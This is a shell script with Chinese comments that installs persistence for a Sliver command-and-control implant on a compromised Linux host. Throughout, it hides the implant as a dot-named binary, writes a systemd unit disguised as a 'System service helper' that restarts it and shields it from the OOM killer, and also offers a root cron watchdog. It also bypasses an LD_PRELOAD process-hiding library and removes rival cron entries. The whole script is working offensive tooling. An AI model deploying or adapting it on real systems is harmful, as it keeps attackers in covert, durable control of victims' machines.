#!/bin/sh
# sliver_persist.sh v1.2 - Sliver 植入体持久化（systemd 常驻 或 cron 看门狗，二选一）
# 用法:
#   sh sliver_persist.sh [--bin /tmp/.sysupd] [--name sysupd] [--token TOKEN]
#                        [--method all|systemd|cron|uninstall] [--interval "*/2 * * * *"] [--dry-run]
# 守卫修复史:
#   v1.1 植入体改写 argv（"(.<name>)"）→ 禁用 pgrep，按 /proc/<pid>/exe 判活 + LDHIDE_BYPASS + flock + 多实例收敛
#   v1.2 安装器同源修复:
#        ① 安装器自身 export LDHIDE_BYPASS=1 且 is_running/kill 全按 basename（跨路径 /tmp/.sysupd 与 /usr/local/lib/.sysupd 同一 agent）
#        ② 安装器入口 flock，并发/重入安装直接退出
#        ③ 安装/卸载时清扫遗留内联 cron（pgrep -x 判活）与其它 token 的旧 cron —— 旧 cron 不删就算新 guard 装好也会继续增殖
#        ④ systemd 路径：先全杀旧实例再 systemctl restart（收敛到 1 个由 systemd 管）；cron/no-systemd 路径：reap 保留 1 个，0 个才拉起
set -u

BIN="${SLIVER_PERSIST_BIN:-/tmp/.sysupd}"
NAME="${SLIVER_PERSIST_NAME:-sysupd}"
TOKEN=""
METHOD="all"
INTERVAL="*/2 * * * *"
DRY=0
while [ $# -gt 0 ]; do
    case "$1" in
        --bin) BIN="$2"; shift 2 ;;
        --name) NAME="$2"; shift 2 ;;
        --token) TOKEN="$2"; shift 2 ;;
        --method) METHOD="$2"; shift 2 ;;
        --interval) INTERVAL="$2"; shift 2 ;;
        --dry-run) DRY=1; shift ;;
        *) shift ;;
    esac
done

# 目标机可能有 libhide.so（LD_PRELOAD 劫持 ls/ps）+ /proc 枚举被隐藏 → 本脚本与 guard 都要绕过
export LDHIDE_BYPASS=1

log() { echo "[sliver_persist] $*"; }
run() { if [ "$DRY" = 1 ]; then log "dry: $*"; else eval "$@ 8>&-"; fi; }   # 8>&-: 子进程(如 systemctl/systemd)别继承安装器锁 fd

if [ -z "$TOKEN" ]; then
    TOKEN=$( (hostname; date +%s; cat /proc/sys/kernel/random/uuid 2>/dev/null) | md5sum | cut -c1-8)
fi

UNIT="sys-${NAME}.service"
UNIT_PATH="/etc/systemd/system/$UNIT"
CRON_PATH="/etc/cron.d/${NAME}-guard-${TOKEN}"
STATE_DIR="/var/lib/.$NAME"
STATE_FILE="$STATE_DIR/$TOKEN.state"
LOG="/var/log/.$NAME.log"
GUARD_PATH="/usr/local/lib/.${NAME}-guard.sh"
PROC=$(basename "$BIN")
LNAME=${PROC#.}                       # 去前导点当作锁名（/run 下不留 ".." 这种怪名）
INSTALL_LOCK="/run/.${LNAME}-install.lock"

# 判活/杀进程统一按 exe basename（忽略被改写的 comm/argv；exe 被删 readlink 带 " (deleted)"）
# 返回 0 = 至少 1 个实例在跑
is_running() {
    for _e in /proc/[0-9]*/exe; do
        _t=$(readlink "$_e" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$PROC"|"$PROC (deleted)") return 0 ;;
        esac
    done
    return 1
}

count_implants() {
    _n=0
    for _e in /proc/[0-9]*/exe; do
        _t=$(readlink "$_e" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$PROC"|"$PROC (deleted)") _n=$((_n + 1)) ;;
        esac
    done
    echo "$_n"
}

# 多实例收敛：留 1 个，其余 kill -9（跨路径视为同一 agent）
reap_implants() {
    _keep=""
    for _e in /proc/[0-9]*/exe; do
        _t=$(readlink "$_e" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$PROC"|"$PROC (deleted)")
                _p=${_e#/proc/}; _p=${_p%/exe}
                [ "$_p" = "$$" ] && continue
                [ "$_p" = "$PPID" ] && continue
                if [ -z "$_keep" ]; then
                    _keep="$_p"
                else
                    kill -9 "$_p" 2>/dev/null
                fi ;;
        esac
    done
}

# 全杀（卸载 / systemd 重启前用）
kill_implant() {
    for _e in /proc/[0-9]*/exe; do
        _t=$(readlink "$_e" 2>/dev/null) || continue
        case "${_t##*/}" in
            "$PROC"|"$PROC (deleted)")
                _p=${_e#/proc/}; _p=${_p%/exe}
                [ "$_p" = "$$" ] && continue
                [ "$_p" = "$PPID" ] && continue
                kill -9 "$_p" 2>/dev/null ;;
        esac
    done
}

# 清扫遗留看门狗：旧版内联 cron（pgrep -x 判活）/ 其它 token 的 cron / etc/crontab 里的行
purge_legacy() {
    for _d in /etc/cron.d /var/spool/cron/crontabs; do
        [ -d "$_d" ] || continue
        for _c in "$_d"/*; do
            [ -f "$_c" ] || continue
            [ "$_c" = "$CRON_PATH" ] && continue
            if grep -qF "$PROC" "$_c" 2>/dev/null; then
                run "rm -f '$_c'"
                log "legacy-cron-removed $_c"
            fi
        done
    done
    if [ -f /etc/crontab ] && grep -qF "$PROC" /etc/crontab 2>/dev/null; then
        run "cp -f /etc/crontab '/etc/crontab.sliver-bak.$TOKEN'"
        run "grep -vF '$PROC' '/etc/crontab.sliver-bak.$TOKEN' > /etc/crontab"
        log "legacy-cron-removed /etc/crontab"
    fi
    # 旧 guard 脚本（老名字/老 token 写死的）一并清掉，稍后按需重写
    if [ -f "$GUARD_PATH" ] && [ "$METHOD" != "uninstall" ]; then
        run "rm -f '$GUARD_PATH'"
    fi
}

if [ "$METHOD" = "uninstall" ]; then
    run "systemctl disable --now '$UNIT' >/dev/null 2>&1"
    run "rm -f '$UNIT_PATH' '$GUARD_PATH'"
    run "rm -f /etc/cron.d/${NAME}-guard-*"
    purge_legacy
    run "systemctl daemon-reload >/dev/null 2>&1"
    if [ "$DRY" = 1 ]; then log "dry: kill $PROC (all paths)"; else kill_implant; fi
    log "uninstalled unit=$UNIT cron=/etc/cron.d/${NAME}-guard-*"
    exit 0
fi

# 安装器互斥：并发/重入（autofill 在 agent 重连时会重跑）直接退出
if command -v flock >/dev/null 2>&1; then
    if ( exec 8>"$INSTALL_LOCK" ) 2>/dev/null; then
        exec 8>"$INSTALL_LOCK"
        flock -n 8 || { log "busy: another install holds $INSTALL_LOCK"; exit 0; }
    fi
fi

if [ ! -f "$BIN" ]; then
    log "bin-missing $BIN"
    exit 1
fi
[ -x "$BIN" ] || chmod 700 "$BIN" 2>/dev/null

HAVE_SYSTEMD=0
if command -v systemctl >/dev/null 2>&1 && [ -d /run/systemd/system ]; then
    HAVE_SYSTEMD=1
fi

USED_SYSTEMD=0
if [ "$HAVE_SYSTEMD" = 1 ] && [ "$METHOD" != "cron" ]; then
    USED_SYSTEMD=1
    if [ "$DRY" = 1 ]; then
        log "dry: write $UNIT_PATH"
    else
        mkdir -p "$STATE_DIR" 2>/dev/null
        cat > "$UNIT_PATH" <<EOF
[Unit]
Description=System service helper
After=network-online.target
Wants=network-online.target
StartLimitIntervalSec=0

[Service]
Type=simple
ExecStart=$BIN
Restart=always
RestartSec=10
Nice=10
OOMScoreAdjust=-600
StandardOutput=null
StandardError=null

[Install]
WantedBy=multi-user.target
EOF
        chmod 644 "$UNIT_PATH"
    fi
    purge_legacy
    run "systemctl daemon-reload >/dev/null 2>&1"
    if [ "$DRY" != 1 ]; then
        # 先按 basename 清掉所有旧实例（含 /tmp 那份）、旧 cron 已在上一步删掉 -> 之后只由 systemd 拉起 1 个
        kill_implant
    fi
    run "systemctl enable '$UNIT' >/dev/null 2>&1"
    run "systemctl restart '$UNIT' >/dev/null 2>&1"
    log "systemd unit=$UNIT"
else
    purge_legacy
    if [ "$DRY" != 1 ]; then
        reap_implants
        if ! is_running; then
            # 8>&- : 别让植入体继承安装器锁 fd（否则锁永不释放，后续安装全被判 busy）
            (setsid nohup "$BIN" >>"$LOG" 2>&1 </dev/null 8>&- &) 2>/dev/null || (nohup "$BIN" >>"$LOG" 2>&1 </dev/null 8>&- &)
        fi
        log "nohup-start cnt=$(count_implants)"
    else
        log "dry: reap + start $BIN"
    fi
fi

# 只在没用 systemd 常驻时写 cron 看门狗（原先 all 会两套都装，双份拉起）
if [ "$USED_SYSTEMD" != 1 ] && [ "$METHOD" != "systemd" ]; then
    if [ "$DRY" = 1 ]; then
        log "dry: write $GUARD_PATH + $CRON_PATH"
    else
        mkdir -p /etc/cron.d /usr/local/lib 2>/dev/null
        cat > "$GUARD_PATH" <<EOF
#!/bin/sh
BIN='$BIN'
NAME='$PROC'
LNAME='$LNAME'
LOG='$LOG'
export LDHIDE_BYPASS=1
if command -v flock >/dev/null 2>&1; then
    exec 9>"/run/.\${LNAME}-guard.lock"
    flock -n 9 || exit 0
fi
keep=""
for e in /proc/[0-9]*/exe; do
    t=\$(readlink "\$e" 2>/dev/null) || continue
    b=\${t##*/}
    case "\$b" in
        "\$NAME"|"\$NAME (deleted)")
            p=\${e#/proc/}; p=\${p%/exe}
            if [ -z "\$keep" ]; then keep="\$p"; else kill -9 "\$p" 2>/dev/null; echo "\$(date +%s) reap \$p" >> "\$LOG.guard"; fi ;;
    esac
done
[ -n "\$keep" ] && exit 0
[ -x "\$BIN" ] || exit 0
echo "\$(date +%s) start" >> "\$LOG.guard"
# 9>&- : 别让植入体继承 guard 锁 fd（否则锁被植入体一直握着，guard 之后每次都在 flock 处 exit 0）
if command -v setsid >/dev/null 2>&1; then
    setsid nohup "\$BIN" >>"\$LOG" 2>&1 </dev/null 9>&- &
else
    nohup "\$BIN" >>"\$LOG" 2>&1 </dev/null 9>&- &
fi
EOF
        chmod 700 "$GUARD_PATH"
        printf '%s root %s >/dev/null 2>&1\n' "$INTERVAL" "$GUARD_PATH" > "$CRON_PATH"
        chmod 644 "$CRON_PATH"
    fi
    log "cron=$CRON_PATH guard=$GUARD_PATH"
fi

if [ "$DRY" != 1 ]; then
    mkdir -p "$STATE_DIR" 2>/dev/null
    printf 'token=%s\nunit=%s\ncron=%s\nbin=%s\n' "$TOKEN" "$UNIT" "$CRON_PATH" "$BIN" > "$STATE_FILE"
    chmod 600 "$STATE_FILE" 2>/dev/null
    # 收尾再 reaper 一次（cron 路径下 guard 几分钟后才跑；这里立刻收敛）
    [ "$USED_SYSTEMD" = 1 ] || reap_implants
    log "done token=$TOKEN cnt=$(count_implants)"
fi
exec 8>&- 2>/dev/null || true
